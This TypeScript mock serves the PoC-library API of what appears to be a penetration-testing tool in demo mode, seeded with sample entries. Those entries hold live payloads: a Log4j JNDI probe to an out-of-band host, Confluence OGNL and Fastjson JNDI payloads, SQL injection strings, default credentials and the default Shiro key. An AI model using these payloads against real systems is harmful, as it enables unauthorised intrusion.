// 演示模式里 PoC 库接口（/api/pocs…）的 mock。
// 真实逻辑都在后端（poc 包、db/pocs.go、server/pocs.go、server/poc_import.go）；这里只求响应形状一致、
// 错误码一致，PoC 库页面在演示模式下能点通：条目是一份手写的演示数据，增删改与导入只存内存、不落盘。
//
// 不 import ../api：这个文件会经 handler 被 node 测试加载，而 api.ts 依赖浏览器与路径别名。

import { isPocCategory, pocSplitList } from "../poc-meta";
import type {
  Poc,
  PocCategory,
  PocFlags,
  PocImportError,
  PocImportJob,
  PocImportRoot,
  PocImportState,
  PocStats,
} from "../types";
import { MockHttpError } from "./delivery-engagement";

const badRequest = (message: string) => new MockHttpError(400, message);

// ── 演示数据 ──────────────────────────────────────────────────────────────────

function seed(id: number, over: Partial<Poc> & Pick<Poc, "key" | "name" | "content">): Poc {
  const day = String(10 + ((id * 3) % 19)).padStart(2, "0");
  const at = `2026-11-${day}T0${id % 10}:${String((id * 7) % 60).padStart(2, "0")}:00Z`;
  return {
    id,
    cve: [],
    product: "",
    vuln_type: "",
    severity: "",
    tags: [],
    description: "",
    refs: [],
    source: "nuclei",
    category: "verify",
    verified: false,
    enabled: true,
    created_at: at,
    updated_at: at,
    ...over,
  };
}

const SEED_POC: Poc[] = [
  seed(1, {
    key: "nuclei:CVE-2021-44228",
    name: "Apache Log4j2 JNDI RCE",
    cve: ["CVE-2021-44228", "CVE-2021-45046"],
    product: "log4j",
    vuln_type: "rce",
    severity: "critical",
    tags: ["cve2021", "log4j", "java", "jndi"],
    description: "JNDI lookup 触发远程类加载；受影响 2.0-beta9 ~ 2.14.1。",
    content:
      // biome-ignore lint/suspicious/noTemplateCurlyInString: PoC 模板原文里的 ${...} 是 nuclei 的占位符，不是 JS 模板字符串。
      'id: CVE-2021-44228\n\ninfo:\n  name: Apache Log4j2 JNDI RCE\n  severity: critical\n\nhttp:\n  - raw:\n      - |\n        GET /examples/legacy/jsp/expr.jsp?x=${jndi:ldap://{{interactsh-url}}/a} HTTP/1.1\n        Host: {{Hostname}}\n    matchers:\n      - type: word\n        part: interactsh_protocol\n        words: ["dns"]\n',
    refs: ["https://nvd.nist.gov/vuln/detail/CVE-2021-44228"],
    verified: true,
    // 关联的 CVE 在 CISA 的在野利用目录里（CVE-2021-44228，2021-12-10 收录）：列表与详情据此挂「在野利用」徽章。
    kev: true,
    kev_added: "2021-12-10",
  }),
  seed(2, {
    key: "nuclei:CVE-2022-26134",
    name: "Confluence OGNL RCE 利用",
    cve: ["CVE-2022-26134"],
    product: "confluence",
    vuln_type: "rce",
    severity: "critical",
    tags: ["confluence", "ognl", "cve2022"],
    description: "OGNL 注入写 webshell；这条是人工标成利用类的，SRC 档看不到。",
    content:
      "POST /pages/doenterpageurls.action HTTP/1.1\nHost: {{Hostname}}\n\nqueryString=%24%7BClass.forName%28%22javax.script.ScriptEngineManager%22%29%7D",
    refs: ["https://nvd.nist.gov/vuln/detail/CVE-2022-26134"],
    category: "exploit",
    verified: true,
  }),
  seed(3, {
    key: "path:notes/sqli.md",
    name: "某后台 SQL注入 笔记",
    product: "mysql",
    vuln_type: "sqli",
    severity: "high",
    tags: ["sqli", "注入", "笔记"],
    description: "id 参数 数字型注入，union 可回显；waf 拦 select，用内联注释绕。",
    content:
      "# 某后台 SQL注入 笔记\n\n- 入口：`/order/detail?id=1`\n- payload：`id=1 union select user(),database(),version() -- +`\n- 取证只做到库名与版本，不拖数据。\n",
    source: "markdown",
    category: "",
  }),
  seed(4, {
    key: "nuclei:springboot-actuator",
    name: "Spring Boot Actuator 未授权访问",
    product: "spring boot",
    vuln_type: "unauth",
    severity: "info",
    tags: ["springboot", "actuator", "exposure"],
    description: "/actuator/env、/actuator/heapdump 未鉴权可读。",
    content: "GET /actuator HTTP/1.1\nHost: {{Hostname}}\n\n# 命中 _links 里出现 env / heapdump 即算暴露",
    refs: ["https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html"],
    category: "recon",
  }),
  seed(5, {
    key: "nuclei:apache-shiro-deserialization",
    name: "Apache Shiro 反序列化 RCE",
    cve: ["CVE-2016-4437"],
    product: "shiro",
    vuln_type: "deserialization",
    severity: "critical",
    tags: ["shiro", "java", "deserialization"],
    description: "rememberMe 的 AES 密钥是默认的 kPH+bIxk5D2deZiIxcaaaA==；会写文件，已停用。",
    content:
      "id: apache-shiro-deserialization\n\ninfo:\n  name: Apache Shiro Deserialization RCE\n  severity: critical\n\n# 需要构造 CommonsBeanutils 链，演示里不附利用体\n",
    category: "exploit",
    enabled: false,
  }),
  seed(6, {
    key: "xray:fastjson-autotype",
    name: "Fastjson 1.2.x 自动类型 RCE",
    cve: ["CVE-2022-25845"],
    product: "fastjson",
    vuln_type: "rce",
    severity: "critical",
    tags: ["fastjson", "java", "autotype"],
    description: "autoType 绕过，@type 指到 JNDI。",
    content:
      'name: poc-yaml-fastjson-autotype\nmanual: true\ntransport: http\nset:\n  r1: randomInt(1000, 2000)\nrules:\n  - method: POST\n    path: "/"\n    body: \'{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{{r1}}.{{interactsh-url}}/Exploit","autoCommit":true}\'\n    expression:\n      body: ""\n',
    source: "xray",
  }),
  seed(7, {
    key: "nuclei:nacos-default-password",
    name: "Nacos 默认口令",
    product: "nacos",
    vuln_type: "weak-password",
    severity: "high",
    tags: ["nacos", "alibaba", "default-login"],
    description: "nacos/nacos 可登录控制台，能读到配置中心的明文口令。",
    content:
      'id: nacos-default-password\n\nhttp:\n  - raw:\n      - |\n        POST /nacos/v1/auth/login HTTP/1.1\n        Host: {{Hostname}}\n        Content-Type: application/x-www-form-urlencoded\n\n        username=nacos&password=nacos\n    matchers-condition: and\n    matchers:\n      - type: word\n        part: body\n        words: [\\"accessToken\\"]\n',
    verified: true,
  }),
  seed(8, {
    key: "nuclei:tomcat-manager-weak",
    name: "Tomcat 弱口令",
    product: "tomcat",
    vuln_type: "weak-password",
    severity: "medium",
    tags: ["tomcat", "manager"],
    description: "manager 页面 tomcat/s3cret 等 top 口令；只验证能否登录，不部署 war。",
    content: "GET /manager/html HTTP/1.1\nHost: {{Hostname}}\nAuthorization: Basic dG9tY2F0OnMzY3JldA==\n",
  }),
  seed(9, {
    key: "nuclei:wordpress-xmlrpc",
    name: "WordPress xmlrpc.php 开放",
    product: "wordpress",
    vuln_type: "exposure",
    severity: "low",
    tags: ["wordpress", "xmlrpc"],
    description: "xmlrpc 开着可被用来爆破与放大攻击。",
    content:
      "POST /xmlrpc.php HTTP/1.1\nHost: {{Hostname}}\n\n<methodCall><methodName>system.listMethods</methodName></methodCall>",
    category: "recon",
  }),
  seed(10, {
    key: "nuclei:swagger-api-docs",
    name: "Swagger API 文档泄露",
    product: "swagger",
    vuln_type: "exposure",
    severity: "info",
    tags: ["swagger", "openapi", "exposure"],
    description: "/swagger-ui.html、/v3/api-docs 未鉴权可读。",
    content: "GET /v3/api-docs HTTP/1.1\nHost: {{Hostname}}\n",
    refs: ["https://swagger.io/docs/specification/basic-structure/"],
    category: "recon",
  }),
  seed(11, {
    key: "manual:自写-sql-注入",
    name: "自写 SQL 注入（手工）",
    cve: ["CVE-2020-1234"],
    product: "mysql",
    vuln_type: "sqli",
    severity: "high",
    tags: ["sqli", "手工"],
    description: "只做到取库名与版本，不拖表。",
    content: "id=1' AND extractvalue(1, concat(0x7e, (SELECT version()))) -- +",
    refs: ["https://example.com/writeups/sqli-basics"],
    source: "manual",
    category: "exploit",
    verified: true,
  }),
  seed(12, {
    key: "nuclei:redis-unauth",
    name: "Redis 未授权访问",
    product: "redis",
    vuln_type: "unauth",
    severity: "high",
    tags: ["redis", "unauth"],
    description: "6379 对外且无口令；只发 PING 与 INFO，不写文件。",
    content:
      'network:\n  - inputs:\n      - data: "PING\\n\\nINFO server\\n\\n"\n    read-size: 2048\n    matchers:\n      - type: word\n        words: ["PONG", "redis_version"]\n',
  }),
  seed(13, {
    key: "path:notes/gateway-weak.md",
    name: "某网关弱口令笔记",
    // 这条笔记没写严重度：演示里「未标注」那一组要有东西可选。
    tags: ["弱口令", "笔记"],
    description: "admin / Admin@123 可登录后台。",
    content: "# 某网关弱口令笔记\n\nadmin / Admin@123 可登录后台，登录后在系统设置里能看到所有用户的明文口令。\n",
    source: "markdown",
    category: "",
  }),
  seed(14, {
    key: "nuclei:xxl-job-unauth-rce",
    name: "xxl-job 执行器未授权 RCE",
    product: "xxl-job",
    vuln_type: "rce",
    severity: "critical",
    tags: ["xxl-job", "java", "hessian"],
    description: "执行器的 RESTful 接口未鉴权，hessian 反序列化；会执行命令，SRC 档不要用。",
    content:
      "id: xxl-job-unauth-rce\n\ninfo:\n  name: xxl-job Executor Unauthenticated RCE\n  severity: critical\n\n# 利用体会执行命令，演示里不附\n",
    category: "exploit",
  }),
];

// 演示里的导入根目录：一个在，一个没建——页面要把「在不在」显示出来。
const MOCK_ROOTS: PocImportRoot[] = [
  { path: "E:\\ARTEX\\pocs", exists: true },
  { path: "D:\\poc-repo\\nuclei-templates", exists: false },
];

// 目录导入任务在演示里走几步轮询走完，以及走完时的计数。
const MOCK_DIR_TICKS = 4;
const MOCK_DIR_TOTALS = { scanned: 960, files: 107, inserted: 96, updated: 8, failed: 3 };
const MOCK_DIR_ERRORS: PocImportError[] = [
  { file: "E:\\ARTEX\\pocs\\nuclei-templates\\README.md", error: "空文件" },
  { file: "E:\\ARTEX\\pocs\\nuclei-templates\\helpers\\wordlist\\technologies.txt", error: "不是 PoC 素材" },
  {
    file: "E:\\ARTEX\\pocs\\nuclei-templates\\http\\cves\\broken.yaml",
    error: "yaml: line 3: could not find expected ':'",
  },
];

// 与后端一致：列表不给 limit 时取 20 条，一次最多 200 条；一次上传最多 2000 个文件。
const MOCK_DEFAULT_LIMIT = 20;
const MOCK_MAX_LIMIT = 200;
const MOCK_MAX_UPLOAD_FILES = 2000;

interface MockPocState {
  pocs: Poc[];
  seq: number;
  jobs: PocImportJob[];
  jobSeq: number;
  ticks: Record<string, number>;
}

let state: MockPocState | null = null;

/** 清掉内存里的演示状态：下一条请求回到初始的演示数据。 */
export function resetMockPocs(): void {
  state = null;
}

function ensure(): MockPocState {
  if (!state) {
    state = { pocs: structuredClone(SEED_POC), seq: SEED_POC.length, jobs: [], jobSeq: 0, ticks: {} };
  }
  return state;
}

const now = () => new Date().toISOString();

// ── 归一化与校验（与后端 poc.Normalize 同口径）─────────────────────────────────

function toStrings(value: unknown): string[] {
  if (typeof value === "string") return pocSplitList(value);
  if (Array.isArray(value))
    return value.filter((item): item is string => typeof item === "string").map((item) => item.trim());
  return [];
}

const text = (value: unknown) => (typeof value === "string" ? value : "");

function requireName(value: unknown): string {
  const name = text(value).replace(/\s+/g, " ").trim();
  if (!name) throw badRequest("invalid poc：名称不能为空");
  return name;
}

function requireCategory(value: unknown): PocCategory {
  const category = text(value).trim().toLowerCase();
  if (!isPocCategory(category)) throw badRequest(`invalid poc：类别 "${text(value).trim()}" 不认识`);
  return category;
}

// 演示用的身份指纹：不必与后端的 sha256 一致，只要同名称同正文得到同一个值。
function mockHash(value: string): string {
  let hash = 5381;
  for (let i = 0; i < value.length; i++) hash = (hash * 33) ^ value.charCodeAt(i);
  return (hash >>> 0).toString(16).padStart(8, "0");
}

// ── 列表与统计 ────────────────────────────────────────────────────────────────

function pocListNumber(raw: string | null, fallback: number, max: number): number {
  const n = raw === null || raw.trim() === "" ? fallback : Number(raw);
  if (!Number.isInteger(n) || n < 0) throw badRequest(`limit 不是非负整数`);
  return Math.min(n <= 0 ? fallback : n, max);
}

function listOf(s: MockPocState, q: URLSearchParams): Poc[] {
  const query = (q.get("q") ?? "").trim();
  if (Array.from(query).length > 500) throw badRequest("invalid poc：检索词超过 500 个字符");
  const tokens = query
    .split(/\s+/)
    .filter(Boolean)
    .slice(0, 8)
    .map((token) => token.toLowerCase());
  // 严重度 / 类型 / 来源三态：参数没带是不限（null）；带了空值是「只要没写这一项的」（空串）。
  const term = (name: string) => (q.has(name) ? (q.get(name) ?? "").trim().toLowerCase() : null);
  const severity = term("severity");
  const vulnType = term("vuln_type");
  const source = term("source");
  const hasCategory = q.has("category");
  const category = hasCategory ? requireCategory((q.get("category") ?? "").trim()) : null;
  const enabledRaw = (q.get("enabled") ?? "").trim().toLowerCase();
  if (enabledRaw && !["1", "0", "true", "false"].includes(enabledRaw))
    throw badRequest("enabled 只认 1 / 0 / true / false");
  const enabled = enabledRaw === "" ? null : enabledRaw === "1" || enabledRaw === "true";
  // 「包含」的项：空串是「这一项为空」，否则是不分大小写的包含。
  const containsOrEmpty = (actual: string, wanted: string) =>
    wanted === "" ? actual === "" : actual.toLowerCase().includes(wanted);
  return s.pocs
    .filter((poc) => {
      const haystack = [
        poc.name,
        poc.product,
        poc.vuln_type,
        poc.severity,
        poc.description,
        poc.content,
        ...(poc.cve ?? []),
        ...(poc.tags ?? []),
        ...(poc.refs ?? []),
      ]
        .join(" ")
        .toLowerCase();
      if (!tokens.every((token) => haystack.includes(token))) return false;
      if (severity !== null && poc.severity !== severity) return false;
      if (vulnType !== null && !containsOrEmpty(poc.vuln_type, vulnType)) return false;
      if (source !== null && !containsOrEmpty(poc.source, source)) return false;
      if (category !== null && poc.category !== category) return false;
      if (enabled !== null && poc.enabled !== enabled) return false;
      return true;
    })
    .sort((a, b) => Date.parse(b.updated_at) - Date.parse(a.updated_at) || b.id - a.id);
}

function listResponse(s: MockPocState, q: URLSearchParams) {
  const limit = pocListNumber(q.get("limit"), MOCK_DEFAULT_LIMIT, MOCK_MAX_LIMIT);
  const offset = pocListNumber(q.get("offset"), 0, Number.MAX_SAFE_INTEGER);
  const all = listOf(s, q);
  return {
    pocs: all.slice(offset, offset + limit).map((poc) => ({ ...poc, content: "" })),
    total: all.length,
    limit,
    offset,
  };
}

function statsOf(s: MockPocState): PocStats {
  const group = (pick: (poc: Poc) => string) => {
    const counts: Record<string, number> = {};
    for (const poc of s.pocs) counts[pick(poc)] = (counts[pick(poc)] ?? 0) + 1;
    return counts;
  };
  return {
    total: s.pocs.length,
    enabled: s.pocs.filter((poc) => poc.enabled).length,
    verified: s.pocs.filter((poc) => poc.verified).length,
    with_cve: s.pocs.filter((poc) => (poc.cve ?? []).length > 0).length,
    by_severity: group((poc) => poc.severity),
    by_vuln_type: group((poc) => poc.vuln_type),
    by_category: group((poc) => poc.category),
    by_source: group((poc) => poc.source),
    search_index: "trigram",
  };
}

// ── 条目的增删改 ──────────────────────────────────────────────────────────────

function findPoc(s: MockPocState, raw: string | undefined): Poc {
  const id = Number(raw);
  if (!/^\d+$/.test(raw ?? "") || !Number.isInteger(id) || id <= 0) throw badRequest("PoC 编号不是正整数");
  const poc = s.pocs.find((item) => item.id === id);
  if (!poc) throw new MockHttpError(404, "PoC 不存在");
  return poc;
}

function createPoc(s: MockPocState, b: Record<string, unknown>): Poc {
  const name = requireName(b.name);
  const category = requireCategory(b.category);
  const content = text(b.content);
  const key = `manual:${mockHash(`${name.toLowerCase()}\0${content}`)}`;
  if (s.pocs.some((poc) => poc.key === key)) throw new MockHttpError(409, "同一条 PoC（同身份）已经存在");
  const at = now();
  const poc: Poc = {
    id: ++s.seq,
    key,
    name,
    cve: toStrings(b.cve).map((item) => (item.toLowerCase().startsWith("cve-") ? item.toUpperCase() : item)),
    product: text(b.product).trim(),
    vuln_type: text(b.vuln_type).trim().toLowerCase(),
    severity: text(b.severity).trim().toLowerCase(),
    tags: toStrings(b.tags).map((item) => item.toLowerCase()),
    description: text(b.description).trim(),
    content,
    refs: toStrings(b.refs),
    source: text(b.source).trim() || "manual",
    category,
    verified: b.verified === true,
    enabled: b.enabled !== false,
    created_at: at,
    updated_at: at,
  };
  s.pocs.push(poc);
  return structuredClone(poc);
}

// 可写内容来自请求体；两个开关没带（不是布尔值）就保留原值，与后端的 tri-state 一致。
function replacePoc(poc: Poc, b: Record<string, unknown>): Poc {
  const name = requireName(b.name);
  const category = requireCategory(b.category);
  Object.assign(poc, {
    name,
    cve: toStrings(b.cve).map((item) => (item.toLowerCase().startsWith("cve-") ? item.toUpperCase() : item)),
    product: text(b.product).trim(),
    vuln_type: text(b.vuln_type).trim().toLowerCase(),
    severity: text(b.severity).trim().toLowerCase(),
    tags: toStrings(b.tags).map((item) => item.toLowerCase()),
    description: text(b.description).trim(),
    content: text(b.content),
    refs: toStrings(b.refs),
    source: text(b.source).trim() || "manual",
    category,
    verified: typeof b.verified === "boolean" ? b.verified : poc.verified,
    enabled: typeof b.enabled === "boolean" ? b.enabled : poc.enabled,
    updated_at: now(),
  });
  return structuredClone(poc);
}

function patchPoc(poc: Poc, b: Record<string, unknown>): Poc {
  const flags: PocFlags = {};
  if (typeof b.enabled === "boolean") flags.enabled = b.enabled;
  if (typeof b.verified === "boolean") flags.verified = b.verified;
  if (b.category !== undefined) flags.category = requireCategory(b.category);
  if (flags.enabled === undefined && flags.verified === undefined && flags.category === undefined) {
    throw badRequest("没有要改的字段（enabled / verified / category）");
  }
  if (flags.enabled !== undefined) poc.enabled = flags.enabled;
  if (flags.verified !== undefined) poc.verified = flags.verified;
  if (flags.category !== undefined) poc.category = flags.category;
  poc.updated_at = now();
  return structuredClone(poc);
}

// ── 导入：上传 ────────────────────────────────────────────────────────────────

function uploadFormat(name: string): string {
  const ext = name.toLowerCase().split(".").pop();
  if (ext === "yaml" || ext === "yml") return "nuclei";
  if (ext === "md" || ext === "markdown") return "markdown";
  if (ext === "json") return "json";
  return "text";
}

/** 浏览器上传在演示模式里的替身：按文件名各建一条，同一份文件再传是更新（人工决定不动）。 */
export function mockImportPocUpload(names: string[]): {
  inserted: number;
  updated: number;
  failed: number;
  errors: PocImportError[];
  formats: Record<string, number>;
} {
  const s = ensure();
  if (names.length === 0) throw badRequest("没有收到文件（表单字段应为 files）");
  if (names.length > MOCK_MAX_UPLOAD_FILES) {
    throw badRequest(`一次最多上传 ${MOCK_MAX_UPLOAD_FILES} 个文件，更多的用目录导入`);
  }
  const out = {
    inserted: 0,
    updated: 0,
    failed: 0,
    errors: [] as PocImportError[],
    formats: {} as Record<string, number>,
  };
  for (const name of names) {
    const format = uploadFormat(name);
    out.formats[format] = (out.formats[format] ?? 0) + 1;
    // 文件名带路径的只取文件名（与后端一致）。
    const base = name.split(/[\\/]/).pop() || name;
    const title = base.replace(/\.[^.]+$/, "") || base;
    const key = `upload:${base.toLowerCase()}`;
    const existing = s.pocs.find((poc) => poc.key === key);
    if (existing) {
      existing.name = title;
      existing.source = format;
      existing.updated_at = now();
      out.updated++;
      continue;
    }
    const at = now();
    s.pocs.push({
      ...seed(++s.seq, { key, name: title, content: `（演示模式）${base} 的内容` }),
      product: title,
      description: `从上传的文件 ${base} 导入`,
      source: format,
      category: "",
      created_at: at,
      updated_at: at,
    });
    out.inserted++;
  }
  return out;
}

// ── 导入：服务器目录（异步任务）────────────────────────────────────────────────

// 把路径收成同一种写法再比：分隔符统一、逐级消掉 . 与 ..、不分大小写。
function normalizeMockPath(raw: string): string {
  const parts: string[] = [];
  for (const part of raw.split(/[\\/]+/)) {
    if (!part || part === ".") continue;
    if (part === "..") parts.pop();
    else parts.push(part.toLowerCase());
  }
  return parts.join("\\");
}

function resolveMockRoot(raw: unknown): PocImportRoot {
  const path = typeof raw === "string" ? raw.trim() : "";
  if (!path) throw badRequest("path 不能为空，也不能超过 4096 个字符");
  const abs = normalizeMockPath(path);
  const root = MOCK_ROOTS.find((item) => {
    const base = normalizeMockPath(item.path);
    return abs === base || abs.startsWith(`${base}\\`);
  });
  if (!root) throw badRequest("path 不在允许导入的根目录内（见 GET /api/pocs/import-roots）");
  if (!root.exists) throw badRequest("目录不存在或读不了");
  return root;
}

function jobView(job: PocImportJob): PocImportJob {
  return structuredClone(job);
}

// 每来一条请求，在跑的任务往前走一步；走完那一步把条目补进库里。
function tickMockPocJobs(s: MockPocState): void {
  for (const job of s.jobs) {
    if (job.state !== "running") continue;
    const tick = (s.ticks[job.id] ?? 0) + 1;
    s.ticks[job.id] = tick;
    const ratio = Math.min(tick, MOCK_DIR_TICKS) / MOCK_DIR_TICKS;
    job.scanned = Math.round(MOCK_DIR_TOTALS.scanned * ratio);
    job.files = Math.round(MOCK_DIR_TOTALS.files * ratio);
    job.inserted = Math.round(MOCK_DIR_TOTALS.inserted * ratio);
    job.updated = Math.round(MOCK_DIR_TOTALS.updated * ratio);
    job.failed = Math.round(MOCK_DIR_TOTALS.failed * ratio);
    job.errors = structuredClone(MOCK_DIR_ERRORS).slice(0, job.failed);
    if (tick < MOCK_DIR_TICKS) {
      job.current = `${job.path}\\http\\cves\\2022\\template-${job.scanned}.yaml`;
      continue;
    }
    Object.assign(job, { ...MOCK_DIR_TOTALS, state: "done", current: undefined, finished_at: now() });
    job.errors = structuredClone(MOCK_DIR_ERRORS);
    for (let i = 1; i <= MOCK_DIR_TOTALS.inserted; i++) {
      const at = now();
      s.pocs.push({
        ...seed(++s.seq, {
          key: `nuclei:demo-template-${s.jobSeq}-${i}`,
          name: `演示导入的模板 ${i}`,
          content: `id: demo-template-${s.jobSeq}-${i}\ninfo:\n  name: 演示导入的模板 ${i}\n  severity: ${["info", "low", "medium", "high"][i % 4]}\n`,
        }),
        product: ["nginx", "apache", "tomcat", "jenkins", "gitlab", "wordpress"][i % 6],
        vuln_type: ["exposure", "unauth", "version", "info"][i % 4],
        severity: ["info", "low", "medium", "high"][i % 4],
        category: i % 4 === 0 ? "recon" : "verify",
        created_at: at,
        updated_at: at,
      });
    }
  }
}

function sortedJobs(s: MockPocState): PocImportJob[] {
  return [...s.jobs].sort((a, b) => {
    if ((a.state === "running") !== (b.state === "running")) return a.state === "running" ? -1 : 1;
    return Number(b.id.slice("poc-import-".length)) - Number(a.id.slice("poc-import-".length));
  });
}

// ── 路由 ──────────────────────────────────────────────────────────────────────

const RUNNING: PocImportState = "running";

/**
 * /api/pocs… 的全部路由，由 handler 在 seg[0] === "pocs" 时转来（m 是方法，seg 是切好的路径段，q 是 query，b 是请求体）。
 * 回包的形状与状态码照后端的 server/pocs.go、server/poc_import.go。
 */
export function mockPocsRoute(m: string, seg: string[], q: URLSearchParams, b: Record<string, unknown>): unknown {
  const s = ensure();
  tickMockPocJobs(s);
  const method = m.toUpperCase();
  const methodNotAllowed = () => new MockHttpError(405, "Method Not Allowed");
  const only = (allowed: string) => {
    if (method !== allowed) throw methodNotAllowed();
  };

  if (seg.length === 1) {
    if (method === "GET") return listResponse(s, q);
    only("POST");
    return createPoc(s, b);
  }
  if (seg[1] === "stats") {
    only("GET");
    return statsOf(s);
  }
  if (seg[1] === "import-roots") {
    only("GET");
    return structuredClone(MOCK_ROOTS);
  }
  // 上传是 multipart，body 到不了这里：演示模式下 api.ts 直接调 mockImportPocUpload。
  if (seg[1] === "import") {
    only("POST");
    throw badRequest("没有收到文件（表单字段应为 files）");
  }
  if (seg[1] === "import-dir") {
    only("POST");
    if (s.jobs.some((job) => job.state === RUNNING))
      throw new MockHttpError(409, "已有目录导入在跑：等它结束，或先取消它");
    const root = resolveMockRoot(b.path);
    const job: PocImportJob = {
      id: `poc-import-${++s.jobSeq}`,
      path: pathOf(root.path, b.path),
      state: RUNNING,
      scanned: 0,
      files: 0,
      truncated: false,
      current: `${root.path}\\`,
      started_at: now(),
      inserted: 0,
      updated: 0,
      failed: 0,
      errors: [],
    };
    s.jobs.unshift(job);
    return jobView(job);
  }
  if (seg[1] === "import-jobs") {
    if (seg.length === 2) {
      only("GET");
      return { jobs: sortedJobs(s).map(jobView) };
    }
    const job = s.jobs.find((item) => item.id === seg[2]);
    if (!job) throw new MockHttpError(404, "没有这个导入任务");
    if (method === "GET") return jobView(job);
    only("DELETE");
    if (job.state === RUNNING) {
      Object.assign(job, { state: "cancelled", finished_at: now(), current: undefined });
      return jobView(job);
    }
    s.jobs = s.jobs.filter((item) => item !== job);
    return { deleted: job.id };
  }
  if (seg.length === 2) {
    const poc = findPoc(s, seg[1]);
    if (method === "GET") return structuredClone(poc);
    if (method === "PUT") return replacePoc(poc, b);
    if (method === "PATCH") return patchPoc(poc, b);
    only("DELETE");
    s.pocs = s.pocs.filter((item) => item !== poc);
    return { deleted: poc.id };
  }
  throw methodNotAllowed();
}

// 任务里记的路径：请求里的路径逐级消掉 . 与 .. 之后，根目录后面的那几级照请求里的写法拼回根目录上。
function pathOf(root: string, raw: unknown): string {
  const kept: string[] = [];
  for (const part of (typeof raw === "string" ? raw.trim() : "").split(/[\\/]+/)) {
    if (!part || part === ".") continue;
    if (part === "..") kept.pop();
    else kept.push(part);
  }
  const extra = kept.slice(normalizeMockPath(root).split("\\").length);
  return extra.length ? `${root}\\${extra.join("\\")}` : root;
}
